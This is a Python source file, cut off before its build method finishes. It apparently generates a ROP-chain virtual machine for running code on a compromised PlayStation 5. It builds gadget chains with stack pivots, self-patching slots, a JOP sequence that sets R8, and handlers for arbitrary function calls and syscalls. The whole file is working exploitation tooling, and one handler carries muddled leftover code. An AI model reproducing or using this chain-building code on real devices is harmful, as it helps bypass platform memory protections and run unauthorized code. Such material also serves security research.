"""ROP interpreter loop — the VM "CPU" built from gadgets.

Generates a fixed ROP chain that fetches, dispatches, and executes VM
instructions from a data buffer.  No executable memory required.

Cycle:  fetch opcode → dispatch via jump table → execute handler →
        advance IP → pivot back to fetch.

The chain is position-dependent: it must be loaded at the base address
given to build().  All absolute addresses (scratch slots, jump table
entries, self-patch targets) are resolved at build time.
"""
import struct

from vm.program import (
    INSN_SIZE,
    OP_ADD,
    OP_BEQ,
    OP_BLT,
    OP_BNE,
    OP_CALL,
    OP_CALLCS,
    OP_HALT,
    OP_LOAD,
    OP_SET,
    OP_STORE,
    OP_SUB,
    OP_SYSCALL,
)

NUM_OPCODES = 13

# Scratch slot indices (each is a qword in the scratch area)
S_IP = 0            # current instruction byte offset
S_INSN_ADDR = 1     # absolute address of current instruction
S_FIELD_A = 2       # decoded instruction field a
S_FIELD_B = 3       # decoded field b
S_FIELD_C = 4       # decoded field c
S_FIELD_D = 5       # decoded field d
S_FIELD_E = 6       # decoded field e
S_FIELD_F = 7       # decoded field f
S_FIELD_G = 8       # decoded field g
S_DST_ADDR = 9      # computed destination register address
S_VAL = 10          # temporary value
S_FN_ADDR = 11      # function address for CALL
S_RETVAL = 12       # return value after CALL
S_TMP0 = 13
S_TMP1 = 14
S_TMP2 = 15
S_CALL_STACK = 16    # top of the call stack area (for CALL handler pivot)
S_BT0 = 17          # branch table entry 0 (must be adjacent to S_BT1)
S_BT1 = 18          # branch table entry 1
NUM_SCRATCH = 19


class _Emitter:
    """Minimal ROP chain builder for the interpreter."""

    def __init__(self, base_addr, lc_base, gadgets):
        self.base = base_addr
        self.lc = lc_base
        self.g = gadgets
        self.buf = bytearray()
        self._links = []  # (source_off, target_off) resolved at build()

    def pos(self):
        return len(self.buf)

    def addr(self, off):
        return self.base + off

    def _ga(self, name):
        return self.lc + self.g[name]

    # ── Gadget emission ──

    def qw(self, v):
        self.buf += struct.pack('<Q', v & 0xFFFFFFFFFFFFFFFF)

    def nop(self):
        self.qw(self._ga('ret'))

    def pop_rdi(self, v):
        self.qw(self._ga('pop_rdi')); self.qw(v)

    def pop_rsi(self, v):
        self.qw(self._ga('pop_rsi')); self.qw(v)

    def pop_rdx(self, v):
        self.qw(self._ga('pop_rdx')); self.qw(v)

    def pop_rcx(self, v):
        self.qw(self._ga('pop_rcx')); self.qw(v)

    def pop_rax(self, v):
        self.qw(self._ga('pop_rax')); self.qw(v)

    def store(self):
        self.qw(self._ga('store'))

    def load_rdi(self):
        self.qw(self._ga('load_rdi'))

    def add_rax_rdi(self):
        self.qw(self._ga('add_rax_rdi'))

    def sub_rax_rdi(self):
        self.qw(self._ga('sub_rax_rdi'))

    def add_eax_eax(self):
        self.qw(self._ga('add_eax_eax'))

    def movzx_eax_al(self):
        self.qw(self._ga('movzx_eax_al'))

    def cmp_sete(self):
        self.qw(self._ga('cmp_sete'))

    def cmp_setb(self):
        self.qw(self._ga('cmp_setb'))

    def pivot(self):
        """Load RSP from [RDI + 0x38] — the standard PS5 stack pivot."""
        self.qw(self._ga('pivot') if 'pivot' in self.g
                else self.lc + 0x39b42)  # fallback to known offset

    # ── Forward references ──

    def link(self, source_off, target_off):
        """At build time, write addr(target_off) into chain[source_off]."""
        self._links.append((source_off, target_off))

    def set(self, off, v):
        struct.pack_into('<Q', self.buf, off, v & 0xFFFFFFFFFFFFFFFF)

    def build(self):
        for s, t in self._links:
            self.set(s, self.addr(t))
        return bytes(self.buf)


class InterpreterBuilder:
    """Incrementally builds the interpreter at a known base address."""

    def __init__(self, chain_base, lc_base, gadgets,
                 regfile_addr, prog_addr, scratch_addr,
                 lk_base=0, lk_offsets=None, call_stack_addr=0):
        self.c = _Emitter(chain_base, lc_base, gadgets)
        self.regfile = regfile_addr
        self.prog = prog_addr
        self.scratch = scratch_addr
        self.call_stack = call_stack_addr
        self.lc = lc_base
        self.g = gadgets
        self.lk = lk_base
        self.lk_off = lk_offsets or {}

        # Handler RSP addresses, filled by _emit_handler_*
        self._handler_offsets = {}
        # Jump table location
        self._jt_off = None
        # Dispatch entry offset
        self._dispatch_off = None
        # Pivot frames
        self._dispatch_frame_off = None   # dispatch writes handler RSP here
        self._return_frame_off = None     # handlers pivot through this to return

    def _scratch(self, idx):
        """Absolute address of scratch slot."""
        return self.scratch + idx * 8

    # ════════════════════════════════════════════════════════════
    # Common patterns
    # ════════════════════════════════════════════════════════════

    def _load_slot(self, addr):
        """RAX = [addr].  Clobbers RDI."""
        self.c.pop_rdi(addr)
        self.c.load_rdi()

    def _store_rax_to(self, addr):
        """[addr] = RAX.  Clobbers RDI."""
        self.c.pop_rdi(addr)
        self.c.store()

    def _add_rax_imm(self, imm):
        """RAX += imm.  Clobbers RDI."""
        self.c.pop_rdi(imm)
        self.c.add_rax_rdi()

    def _indirect_load_from_rax(self):
        """RAX = [RAX].  Self-patches a pop_rdi, then loads.
        Clobbers RDI.  Returns the patch source offset."""
        patch_src = self.c.pos() + 8
        self.c.pop_rdi(0)  # placeholder → addr of target pop_rdi imm
        self.c.store()      # chain[target_imm] = RAX (the dynamic addr)

        target_imm = self.c.pos() + 8
        self.c.pop_rdi(0)  # ← patched at runtime to dynamic addr
        self.c.load_rdi()   # RAX = [dynamic addr]

        self.c.link(patch_src, target_imm)
        return patch_src

    def _fetch_insn_field(self, field_byte_off, dst_scratch_idx):
        """Read instruction field at current IP + field_byte_off.
        Stores result in scratch[dst] and leaves it in RAX."""
        self._load_slot(self._scratch(S_INSN_ADDR))
        self._add_rax_imm(field_byte_off)
        self._indirect_load_from_rax()
        self._store_rax_to(self._scratch(dst_scratch_idx))

    def _load_reg_value(self, offset_scratch_idx, dst_scratch_idx):
        """Load a register value given its byte offset in scratch[offset_scratch].
        Stores result in scratch[dst] and leaves it in RAX."""
        self._load_slot(self._scratch(offset_scratch_idx))
        self._add_rax_imm(self.regfile)
        self._indirect_load_from_rax()
        self._store_rax_to(self._scratch(dst_scratch_idx))

    def _store_val_to_reg(self, offset_scratch_idx, value_scratch_idx):
        """Write scratch[value] to regfile[scratch[offset]].
        Clobbers RAX, RDI."""
        # Compute destination address
        self._load_slot(self._scratch(offset_scratch_idx))
        self._add_rax_imm(self.regfile)
        self._store_rax_to(self._scratch(S_DST_ADDR))

        # Self-patch pop_rdi with dst addr, then load value, then store
        self._load_slot(self._scratch(S_DST_ADDR))
        patch_src = self.c.pos() + 8
        self.c.pop_rdi(0)
        self.c.store()

        self._load_slot(self._scratch(value_scratch_idx))

        target_imm = self.c.pos() + 8
        self.c.pop_rdi(0)  # ← patched to dst addr
        self.c.store()      # [dst addr] = value

        self.c.link(patch_src, target_imm)

    def _advance_ip_and_dispatch(self):
        """IP += INSN_SIZE, then pivot to dispatch."""
        self._load_slot(self._scratch(S_IP))
        self._add_rax_imm(INSN_SIZE)
        self._store_rax_to(self._scratch(S_IP))
        self._goto_dispatch()

    def _goto_dispatch(self):
        """Pivot back to the dispatch entry.
        Uses _return_frame (always points to dispatch_off), NOT
        _dispatch_frame (which the dispatch overwrites with handler RSP)."""
        self.c.pop_rdi(self.c.addr(self._return_frame_off))
        self.c.pivot()

    def _branch_to_ip_and_dispatch(self, ip_scratch_idx):
        """Set IP from scratch[idx] (absolute byte offset), then dispatch."""
        self._load_slot(self._scratch(ip_scratch_idx))
        self._store_rax_to(self._scratch(S_IP))
        self._goto_dispatch()

    # ════════════════════════════════════════════════════════════
    # Dispatch
    # ════════════════════════════════════════════════════════════

    def _emit_dispatch(self):
        """Emit the fetch + dispatch sequence.
        Reads opcode from program[IP], indexes the jump table, pivots."""
        self._dispatch_off = self.c.pos()
        self.c.qw(0)  # consumed by: mov rsp,[rdi+0x38]; pop rdi; ret

        # Compute insn_addr = prog_base + IP
        self._load_slot(self._scratch(S_IP))
        self._add_rax_imm(self.prog)
        self._store_rax_to(self._scratch(S_INSN_ADDR))

        # Fetch opcode = [insn_addr + 0]
        self._indirect_load_from_rax()  # RAX = opcode

        # opcode × 8 for jump table index
        self.c.add_eax_eax()  # ×2
        self.c.add_eax_eax()  # ×4
        self.c.add_eax_eax()  # ×8

        # RAX = &jump_table[opcode]
        self._add_rax_imm(self.c.addr(self._jt_off))

        # Load handler frame address from jump table
        self._indirect_load_from_rax()  # RAX = handler pivot frame addr

        # Store to dispatch frame [+0x38] and pivot
        self._store_rax_to(self.c.addr(self._dispatch_frame_off) + 0x38)
        self.c.pop_rdi(self.c.addr(self._dispatch_frame_off))
        self.c.pivot()

    # ════════════════════════════════════════════════════════════
    # Handlers
    # ════════════════════════════════════════════════════════════

    def _handler_start(self, opcode):
        """Record the start of a handler.
        Emits a dummy qword eaten by the pivot's pop rdi."""
        self._handler_offsets[opcode] = self.c.pos()
        self.c.qw(0)  # consumed by: mov rsp,[rdi+0x38]; pop rdi; ret

    def _emit_halt(self):
        """HALT: exit the thread cleanly via syscall thr_exit(0).
        Uses the libkernel clean_syscall stub if available, otherwise
        falls back to an infinite usleep loop via _goto_dispatch on
        a self-resetting IP."""
        self._handler_start(OP_HALT)
        if self.lk and 'clean_syscall' in self.lk_off:
            SYS_THR_EXIT = 431
            self.c.pop_rax(SYS_THR_EXIT)
            self.c.pop_rdi(0)
            self.c.qw(self.lk + self.lk_off['clean_syscall'])
        else:
            # No clean_syscall available — park the thread by jumping
            # back to dispatch with IP pointing at this HALT instruction.
            # The dispatch will re-enter HALT, which re-enters dispatch, etc.
            # This is a tight infinite loop but won't crash.
            self._goto_dispatch()

    def _emit_set(self):
        """SET dst_reg = imm64."""
        self._handler_start(OP_SET)
        # field_a = dst offset, field_b = immediate
        self._fetch_insn_field(0x08, S_FIELD_A)
        self._fetch_insn_field(0x10, S_VAL)
        self._store_val_to_reg(S_FIELD_A, S_VAL)
        self._advance_ip_and_dispatch()

    def _emit_load(self):
        """LOAD dst = *addr_reg."""
        self._handler_start(OP_LOAD)
        self._fetch_insn_field(0x08, S_FIELD_A)  # dst offset
        self._fetch_insn_field(0x10, S_FIELD_B)  # addr reg offset
        self._load_reg_value(S_FIELD_B, S_VAL)   # VAL = addr
        # Dereference: VAL = [addr]
        self._load_slot(self._scratch(S_VAL))
        self._indirect_load_from_rax()
        self._store_rax_to(self._scratch(S_VAL))
        self._store_val_to_reg(S_FIELD_A, S_VAL)
        self._advance_ip_and_dispatch()

    def _emit_store(self):
        """STORE *addr_reg = val_reg."""
        self._handler_start(OP_STORE)
        self._fetch_insn_field(0x10, S_FIELD_B)  # addr reg offset
        self._fetch_insn_field(0x18, S_FIELD_C)  # val reg offset
        self._load_reg_value(S_FIELD_B, S_TMP0)  # TMP0 = address
        self._load_reg_value(S_FIELD_C, S_VAL)   # VAL = value

        # Store value to [address] via self-patch
        self._load_slot(self._scratch(S_TMP0))
        patch_src = self.c.pos() + 8
        self.c.pop_rdi(0)
        self.c.store()

        self._load_slot(self._scratch(S_VAL))

        target_imm = self.c.pos() + 8
        self.c.pop_rdi(0)
        self.c.store()

        self.c.link(patch_src, target_imm)
        self._advance_ip_and_dispatch()

    def _emit_binop(self, opcode, use_sub=False):
        """ADD or SUB: dst = a ± b."""
        self._handler_start(opcode)
        self._fetch_insn_field(0x08, S_FIELD_A)  # dst offset
        self._fetch_insn_field(0x10, S_FIELD_B)  # a reg offset
        self._fetch_insn_field(0x18, S_FIELD_C)  # b reg offset
        self._load_reg_value(S_FIELD_B, S_TMP0)  # TMP0 = a
        self._load_reg_value(S_FIELD_C, S_TMP1)  # TMP1 = b

        # RAX = a, RDI = b, then add/sub
        self._load_slot(self._scratch(S_TMP0))
        # Self-patch pop_rdi with b value
        self._load_slot(self._scratch(S_TMP1))
        self._store_rax_to(self._scratch(S_TMP2))
        self._load_slot(self._scratch(S_TMP0))
        self.c.pop_rdi(self._scratch(S_TMP2))
        self.c.load_rdi()  # RDI from memory... no, this loads to RAX

        # Hmm, need b in RDI and a in RAX.
        # Pattern: save b to a pop_rdi target, load a into RAX, execute
        self._load_slot(self._scratch(S_TMP1))  # RAX = b
        patch_src = self.c.pos() + 8
        self.c.pop_rdi(0)
        self.c.store()  # chain[target_imm] = b

        self._load_slot(self._scratch(S_TMP0))  # RAX = a

        target_imm = self.c.pos() + 8
        self.c.pop_rdi(0)  # ← patched to b
        if use_sub:
            self.c.sub_rax_rdi()
        else:
            self.c.add_rax_rdi()

        self.c.link(patch_src, target_imm)

        self._store_rax_to(self._scratch(S_VAL))
        self._store_val_to_reg(S_FIELD_A, S_VAL)
        self._advance_ip_and_dispatch()

    def _emit_branch(self, opcode):
        """BEQ/BNE/BLT: compare two regs, conditionally set IP.

        The branch table holds pointers to scratch slots:
          bt[0] → &scratch holding one IP value
          bt[1] → &scratch holding the other IP value
        After indexing bt[cond], two dereferences yield the target IP.
        For BNE the table entries are swapped vs BEQ/BLT.
        """
        self._handler_start(opcode)

        # 1. Fetch instruction fields
        self._fetch_insn_field(0x08, S_FIELD_A)  # branch target IP
        self._fetch_insn_field(0x10, S_FIELD_B)  # a reg offset
        self._fetch_insn_field(0x18, S_FIELD_C)  # b reg offset
        self._load_reg_value(S_FIELD_B, S_TMP0)  # TMP0 = a value
        self._load_reg_value(S_FIELD_C, S_TMP1)  # TMP1 = b value

        # 2. Compute fall-through IP = IP + INSN_SIZE
        self._load_slot(self._scratch(S_IP))
        self._add_rax_imm(INSN_SIZE)
        self._store_rax_to(self._scratch(S_TMP2))

        # 3. Compare: self-patch pop_rdi/pop_rsi with register values
        self._load_slot(self._scratch(S_TMP0))
        p_rdi = self.c.pos() + 8
        self.c.pop_rdi(0)
        self.c.store()

        self._load_slot(self._scratch(S_TMP1))
        p_rsi = self.c.pos() + 8
        self.c.pop_rdi(0)
        self.c.store()

        rdi_imm = self.c.pos() + 8
        self.c.pop_rdi(0)
        rsi_imm = self.c.pos() + 8
        self.c.pop_rsi(0)
        self.c.link(p_rdi, rdi_imm)
        self.c.link(p_rsi, rsi_imm)

        if opcode in (OP_BEQ, OP_BNE):
            self.c.cmp_sete()      # AL = 1 if equal
        else:
            self.c.cmp_setb()      # AL = 1 if a < b (unsigned)

        self.c.movzx_eax_al()     # RAX = 0 or 1
        self.c.add_eax_eax()      # ×2
        self.c.add_eax_eax()      # ×4
        self.c.add_eax_eax()      # RAX = 0 or 8

        # 4. Build branch table in scratch slots S_BT0/S_BT1 (NOT in
        #    the chain — data in the code path causes ret-to-data crash).
        #    S_BT0 and S_BT1 are adjacent: scratch[17] and scratch[18].
        #    bt[idx] holds the ADDRESS of a scratch slot with the IP value.
        #    RAX = 0 selects bt[0], RAX = 8 selects bt[1].
        self._store_rax_to(self._scratch(S_VAL))  # save index

        if opcode == OP_BNE:
            bt0_val = self._scratch(S_FIELD_A)   # taken
            bt1_val = self._scratch(S_TMP2)      # fall-through
        else:
            bt0_val = self._scratch(S_TMP2)      # fall-through
            bt1_val = self._scratch(S_FIELD_A)   # taken

        self.c.pop_rax(bt0_val)
        self.c.pop_rdi(self._scratch(S_BT0))
        self.c.store()
        self.c.pop_rax(bt1_val)
        self.c.pop_rdi(self._scratch(S_BT1))
        self.c.store()

        # 5. Index into scratch-based branch table
        self._load_slot(self._scratch(S_VAL))
        self._add_rax_imm(self._scratch(S_BT0))
        self._indirect_load_from_rax()     # RAX = bt[idx] = &scratch[target]
        self._indirect_load_from_rax()     # RAX = scratch[target] = IP value

        self._store_rax_to(self._scratch(S_IP))
        self._goto_dispatch()

    def _emit_call_preamble(self):
        """Shared preamble for CALL and CALLCS: fetch fields + load args."""
        self._fetch_insn_field(0x08, S_FIELD_A)  # dst reg offset
        self._fetch_insn_field(0x10, S_FIELD_B)  # fn reg offset
        self._fetch_insn_field(0x18, S_FIELD_C)  # arg1 reg offset
        self._fetch_insn_field(0x20, S_FIELD_D)  # arg2 reg offset
        self._fetch_insn_field(0x28, S_FIELD_E)  # arg3 reg offset
        self._fetch_insn_field(0x30, S_FIELD_F)  # arg4 reg offset
        self._fetch_insn_field(0x38, S_FIELD_G)  # arg5 reg offset

        self._load_reg_value(S_FIELD_B, S_FN_ADDR)
        self._load_reg_value(S_FIELD_C, S_TMP0)   # arg1
        self._load_reg_value(S_FIELD_D, S_TMP1)   # arg2
        self._load_reg_value(S_FIELD_E, S_TMP2)   # arg3
        self._load_reg_value(S_FIELD_F, S_VAL)    # arg4

    def _emit_call_postamble(self):
        """Shared postamble: store return value + advance IP + dispatch."""
        self._store_rax_to(self._scratch(S_RETVAL))
        self._store_val_to_reg(S_FIELD_A, S_RETVAL)
        self._advance_ip_and_dispatch()

    def _emit_call_direct(self):
        """CALL (direct): self-patch pop_rdi/rsi/rdx/rcx + call site.
        Only safe for thin wrappers with tiny stack frames."""
        self._handler_start(OP_CALL)
        self._emit_call_preamble()

        # Patch fn → call site
        self._load_slot(self._scratch(S_FN_ADDR))
        call_ps = self.c.pos() + 8
        self.c.pop_rdi(0); self.c.store()

        # Patch arg1-3
        self._load_slot(self._scratch(S_TMP0))
        a1_ps = self.c.pos() + 8
        self.c.pop_rdi(0); self.c.store()

        self._load_slot(self._scratch(S_TMP1))
        a2_ps = self.c.pos() + 8
        self.c.pop_rdi(0); self.c.store()

        self._load_slot(self._scratch(S_TMP2))
        a3_ps = self.c.pos() + 8
        self.c.pop_rdi(0); self.c.store()

        # Patch arg4
        self._load_slot(self._scratch(S_VAL))
        a4_ps = self.c.pos() + 8
        self.c.pop_rdi(0); self.c.store()

        # Aligned call sequence
        if (self.c.pos() // 8) % 2 == 0:
            self.c.nop()

        a1_imm = self.c.pos() + 8
        self.c.pop_rdi(0)
        a2_imm = self.c.pos() + 8
        self.c.pop_rsi(0)
        a3_imm = self.c.pos() + 8
        self.c.pop_rdx(0)
        a4_imm = self.c.pos() + 8
        self.c.pop_rcx(0)
        call_site = self.c.pos()
        self.c.qw(0)

        self.c.link(call_ps, call_site)
        self.c.link(a1_ps, a1_imm)
        self.c.link(a2_ps, a2_imm)
        self.c.link(a3_ps, a3_imm)
        self.c.link(a4_ps, a4_imm)

        self._emit_call_postamble()

    def _emit_call_cs(self):
        """CALLCS (call-stack pivot): pivots RSP to the mmap'd call stack
        for the function call, then pivots back.  Safe for any function."""
        self._handler_start(OP_CALLCS)
        self._emit_call_preamble()

        CS = self.call_stack
        if not hasattr(self, '_cs_refs'):
            self._cs_refs = []

        # Restore gadget addresses (clobbered by prior call's stack frame)
        for gadget, cs_off in [
            (self.lc + self.g['pop_rdi'], 0x00),
            (self.lc + self.g['pop_rsi'], 0x10),
            (self.lc + self.g['pop_rdx'], 0x20),
            (self.lc + self.g['pop_rcx'], 0x30),
        ]:
            self.c.pop_rax(gadget)
            ref_pos = self.c.pos() + 8
            self.c.pop_rdi(CS + cs_off)
            self.c.store()
            self._cs_refs.append((ref_pos, cs_off))

        # Patch arg1-4 + fn into the call stack
        for scratch_idx, cs_off in [
            (S_TMP0, 0x08),     # arg1
            (S_TMP1, 0x18),     # arg2
            (S_TMP2, 0x28),     # arg3
            (S_VAL,  0x38),     # arg4
            (S_FN_ADDR, 0x40),  # fn_addr
        ]:
            self._load_slot(self._scratch(scratch_idx))
            ref_pos = self.c.pos() + 8
            self.c.pop_rdi(CS + cs_off)
            self.c.store()
            self._cs_refs.append((ref_pos, cs_off))

        # R8 (arg5) via JOP in the CHAIN (not on call stack).
        has_r8 = bool(self.lk and self.lk_off.get('pop_rbx_r14'))
        if has_r8:
            self._load_reg_value(S_FIELD_G, S_RETVAL)

            self._load_slot(self._scratch(S_RETVAL))
            r8_val_slot = self.c.pos() + 8
            self.c.pop_rdi(0); self.c.store()

            self.c.pop_rax(
                self.lk + self.lk_off['mov_r8_rbx_call_r14'])
            r8_mov_slot = self.c.pos() + 8
            self.c.pop_rdi(0); self.c.store()

            jop_start = self.c.pos()
            self.c.qw(self.lk + self.lk_off['pop_rbx_r14'])
            self.c.qw(0)  # arg5 value (self-patched)
            self.c.qw(self.lc + self.g['pop_rdi'])  # r14
            self.c.qw(self.lk + self.lk_off['mov_r8_rbx_call_r14'])

            self.c.link(r8_val_slot, jop_start + 8)
            self.c.link(r8_mov_slot, jop_start + 24)

        # Write return address → CS+0xB8 (return_frame[+0x38])
        self.c.pop_rax(0)  # patched to post_call addr
        ret_patch = self.c.pos() - 8
        ret_ref = self.c.pos() + 8
        self.c.pop_rdi(CS + 0xB8)
        self.c.store()
        self._cs_refs.append((ret_ref, 0xB8))

        # Pivot RSP to call stack
        frame_rdi_slot = self.c.pos() + 8
        self.c.pop_rdi(0)
        self.c.pivot()

        # Post-call: return pivot lands here
        post_call_real = self.c.pos()
        self.c.qw(0)  # dummy eaten by return pivot's pop_rdi

        # Save for deferred pivot frame
        self._cs_pivot_frame_rdi_slot = frame_rdi_slot
        self._cs_ret_patch = ret_patch
        self._cs_target = CS - 0x08
        self._post_call_off = post_call_real

        self._emit_call_postamble()

        # ── Deferred pivot frame (after all handler code) ──
        call_pivot_frame = self.c.pos()
        for _ in range(7):
            self.c.qw(0)
        pivot_target_pos = self.c.pos()
        self.c.qw(self._cs_target)  # [+0x38] → call stack entry
        self.c.set(self._cs_pivot_frame_rdi_slot,
                   self.c.addr(call_pivot_frame))
        self.c.set(self._cs_ret_patch,
                   self.c.addr(self._post_call_off))
        self._cs_refs.append((pivot_target_pos, -0x08))
        del self._cs_pivot_frame_rdi_slot

    def _emit_syscall(self):
        """SYSCALL nr_reg(arg1..4) → dst_reg.

        Sets RAX from nr_reg, RDI/RSI/RDX/RCX from arg registers,
        then calls clean_syscall.  4 args max (no R8 JOP needed).
        """
        self._handler_start(OP_SYSCALL)
        self._fetch_insn_field(0x08, S_FIELD_A)  # dst reg offset
        self._fetch_insn_field(0x10, S_FIELD_B)  # syscall nr reg offset
        self._fetch_insn_field(0x18, S_FIELD_C)  # arg1 reg offset
        self._fetch_insn_field(0x20, S_FIELD_D)  # arg2 reg offset
        self._fetch_insn_field(0x28, S_FIELD_E)  # arg3 reg offset
        self._fetch_insn_field(0x30, S_FIELD_F)  # arg4 reg offset

        self._load_reg_value(S_FIELD_B, S_FN_ADDR)  # syscall nr
        self._load_reg_value(S_FIELD_C, S_TMP0)     # arg1
        self._load_reg_value(S_FIELD_D, S_TMP1)     # arg2
        self._load_reg_value(S_FIELD_E, S_TMP2)     # arg3
        self._load_reg_value(S_FIELD_F, S_VAL)      # arg4

        # Self-patch: syscall nr → pop_rax, args → pop_rdi/rsi/rdx/rcx
        self._load_slot(self._scratch(S_FN_ADDR))
        nr_ps = self.c.pos() + 8
        self.c.pop_rdi(0); self.c.store()

        self._load_slot(self._scratch(S_TMP0))
        a1_ps = self.c.pos() + 8
        self.c.pop_rdi(0); self.c.store()

        self._load_slot(self._scratch(S_TMP1))
        a2_ps = self.c.pos() + 8
        self.c.pop_rdi(0); self.c.store()

        self._load_slot(self._scratch(S_TMP2))
        a3_ps = self.c.pos() + 8
        self.c.pop_rdi(0); self.c.store()

        self._load_slot(self._scratch(S_VAL))
        a4_ps = self.c.pos() + 8
        self.c.pop_rdi(0); self.c.store()

        # Aligned call sequence: pop_rax(nr) + pop_rdi/rsi/rdx/rcx + clean_syscall
        if (self.c.pos() // 8) % 2 == 0:
            self.c.nop()

        nr_imm = self.c.pos() + 8
        self.c.pop_rax(0)
        a1_imm = self.c.pos() + 8
        self.c.pop_rdi(0)
        a2_imm = self.c.pos() + 8
        self.c.pop_rsi(0)
        a3_imm = self.c.pos() + 8
        self.c.pop_rdx(0)
        a4_imm = self.c.pos() + 8
        self.c.pop_rcx(0)
        self.c.qw(self.lk + self.lk_off['clean_syscall'])

        self.c.link(nr_ps, nr_imm)
        self.c.link(a1_ps, a1_imm)
        self.c.link(a2_ps, a2_imm)
        self.c.link(a3_ps, a3_imm)
        self.c.link(a4_ps, a4_imm)

        self._emit_call_postamble()

    def _emit_syscall5(self):
        """SYSCALL5 nr_reg(arg1..5) → dst_reg.

        Like SYSCALL but sets R8 from arg5 via the JOP gadget sequence:
          pop_rbx_r14 → rbx=arg5, r14=&clean_syscall_ptr
          mov_r8_rbx; call [r14] → R8=arg5, then executes clean_syscall

        The JOP runs inline on the interpreter stack — no call-stack pivot.
        Safe to use after aio_multi_wait (which corrupts the call stack).
        """
        from vm.program import OP_SYSCALL5
        self._handler_start(OP_SYSCALL5)
        self._fetch_insn_field(0x08, S_FIELD_A)  # dst reg offset
        self._fetch_insn_field(0x10, S_FIELD_B)  # syscall nr reg offset
        self._fetch_insn_field(0x18, S_FIELD_C)  # arg1 reg offset
        self._fetch_insn_field(0x20, S_FIELD_D)  # arg2 reg offset
        self._fetch_insn_field(0x28, S_FIELD_E)  # arg3 reg offset
        self._fetch_insn_field(0x30, S_FIELD_F)  # arg4 reg offset
        self._fetch_insn_field(0x38, S_FIELD_G)  # arg5 reg offset (R8)

        self._load_reg_value(S_FIELD_B, S_FN_ADDR)  # syscall nr
        self._load_reg_value(S_FIELD_C, S_TMP0)     # arg1
        self._load_reg_value(S_FIELD_D, S_TMP1)     # arg2
        self._load_reg_value(S_FIELD_E, S_TMP2)     # arg3
        self._load_reg_value(S_FIELD_F, S_VAL)      # arg4
        self._load_reg_value(S_FIELD_G, S_RETVAL)   # arg5 (for R8)

        # Repair: call r14 clobbers the mov_r8 slot on prior execution.
        # Restore it here (RAX/RDI are free before self-patching).
        mov_r8_addr = self.lk + self.lk_off['mov_r8_rbx_call_r14']
        self.c.pop_rax(mov_r8_addr)
        jop_repair_ref = self.c.pos() + 8
        self.c.pop_rdi(0); self.c.store()

        # Self-patch: syscall nr → pop_rax, args → pop_rdi/rsi/rdx/rcx
        self._load_slot(self._scratch(S_FN_ADDR))
        nr_ps = self.c.pos() + 8
        self.c.pop_rdi(0); self.c.store()

        self._load_slot(self._scratch(S_TMP0))
        a1_ps = self.c.pos() + 8
        self.c.pop_rdi(0); self.c.store()

        self._load_slot(self._scratch(S_TMP1))
        a2_ps = self.c.pos() + 8
        self.c.pop_rdi(0); self.c.store()

        self._load_slot(self._scratch(S_TMP2))
        a3_ps = self.c.pos() + 8
        self.c.pop_rdi(0); self.c.store()

        self._load_slot(self._scratch(S_VAL))
        a4_ps = self.c.pos() + 8
        self.c.pop_rdi(0); self.c.store()

        # Self-patch: arg5 → JOP rbx value
        self._load_slot(self._scratch(S_RETVAL))
        r8_ps = self.c.pos() + 8
        self.c.pop_rdi(0); self.c.store()

        # JOP for R8: sets R8 from arg5, then chains into clean_syscall.
        #
        # `call r14` pushes a return address at RSP-8, clobbering the
        # [mov_r8] slot. This makes the handler SINGLE-USE per dispatch
        # cycle. The _emit_call_postamble re-dispatches from the jump
        # table, which re-enters the handler fresh each time — but the
        # clobbered slot persists in memory.
        #
        # NOTE: `call r14` clobbers the mov_r8 slot (push at RSP-8).
        # This makes SYSCALL5 single-fire — the second execution of
        # the same handler hits the clobbered slot. This is acceptable
        # because each SYSCALL5 in the program dispatches through the
        # jump table, which re-enters the handler. The self-patching
        # for arg values (nr, args, r8) runs before the JOP and
        # restores everything EXCEPT the mov_r8 slot. TODO: fix this
        # for programs that need multiple SYSCALL5 calls.

        # Aligned call sequence
        if (self.c.pos() // 8) % 2 == 0:
            self.c.nop()

        nr_imm = self.c.pos() + 8
        self.c.pop_rax(0)
        a1_imm = self.c.pos() + 8
        self.c.pop_rdi(0)
        a2_imm = self.c.pos() + 8
        self.c.pop_rsi(0)
        a3_imm = self.c.pos() + 8
        self.c.pop_rdx(0)
        a4_imm = self.c.pos() + 8
        self.c.pop_rcx(0)
        self.c.qw(self.lk + self.lk_off['pop_rbx_r14'])
        r8_imm = self.c.pos()
        self.c.qw(0)                                        # RBX = arg5 (patched)
        self.c.qw(self.lc + self.g['pop_rdi'])              # R14 = pop_rdi
        jop_mov_slot = self.c.pos()
        self.c.qw(self.lk + self.lk_off['mov_r8_rbx_call_r14'])
        self.c.qw(self.lk + self.lk_off['clean_syscall'])

        self.c.link(nr_ps, nr_imm)
        self.c.link(a1_ps, a1_imm)
        self.c.link(a2_ps, a2_imm)
        self.c.link(a3_ps, a3_imm)
        self.c.link(a4_ps, a4_imm)
        self.c.link(r8_ps, r8_imm)
        self.c.link(jop_repair_ref, jop_mov_slot)

        self._emit_call_postamble()

    # ════════════════════════════════════════════════════════════
    # Build
    # ════════════════════════════════════════════════════════════

    def build(self, worker_thread=False):
        """Generate the complete interpreter ROP chain.

        Args:
            worker_thread: if True, the blob entry point is designed
                for use with pthread_create via a pivot gadget.
                The bootstrap calls: pthread_create(h, NULL, LC+pivot, &frame)
                where frame[+0x38] = blob_base.  The pivot sets RSP to
                blob_base, pop_rdi eats the first qword, ret hits the
                second.  So the chain starts with a dummy qword (eaten
                by pop_rdi) followed by the trampoline.

                conn_fd is passed through the register file, not the
                pthread arg, since the pivot's pop_rdi clobbers RDI.

        Returns bytes."""

        if worker_thread:
            self.c.qw(0)  # consumed by pivot's pop_rdi

        # ── Entry trampoline ──
        # Redirects RSP into the dispatch entry (which lives after
        # the jump table and frame data).
        tramp_rdi_imm = self.c.pos() + 8
        self.c.pop_rdi(0)       # ← patched to dispatch_frame addr
        self.c.pivot()

        # Reserve space for jump table and dispatch frame
        self._jt_off = self.c.pos()
        for _ in range(NUM_OPCODES):
            self.c.qw(0)  # placeholder, filled after handlers are emitted

        self._dispatch_frame_off = self.c.pos()
        for _ in range(8):  # 0x40 bytes — dispatch writes handler RSP here
            self.c.qw(0)

        self._return_frame_off = self.c.pos()
        for _ in range(8):  # 0x40 bytes — handlers use this to return to dispatch
            self.c.qw(0)

        # Emit dispatch sequence
        self._emit_dispatch()

        # Dispatch frame: initial entry from trampoline
        self.c.set(self._dispatch_frame_off + 0x38,
                   self.c.addr(self._dispatch_off))

        # Return frame: always points to dispatch (never overwritten)
        self.c.set(self._return_frame_off + 0x38,
                   self.c.addr(self._dispatch_off))

        # Patch the entry trampoline to point to the dispatch frame
